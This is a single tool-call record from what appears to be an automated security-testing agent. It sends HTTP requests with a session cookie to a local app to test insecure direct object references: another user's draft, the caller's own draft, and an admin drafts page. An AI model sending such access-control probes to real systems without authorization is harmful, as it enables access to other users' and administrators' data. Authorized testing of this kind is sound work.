# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"attempt=16 在当前 attempt 内重采 IDOR 三态报文（/edit_draft/1 越权、/edit_draft/2 自身、/admin/drafts 垂直越权）","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"keyword":"admin_draft","max-requests":3,"packet":"GET {{list(/edit_draft/1|/edit_draft/2|/admin/drafts)}} HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimQqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.axTwYw.2VfkHzjeYMYaNU6dw1Ss4_Gc-JA\r\n\r\n","save-packet":true,"timeout":10},"identifier":"a16_idor_three_state_recapture"}
```

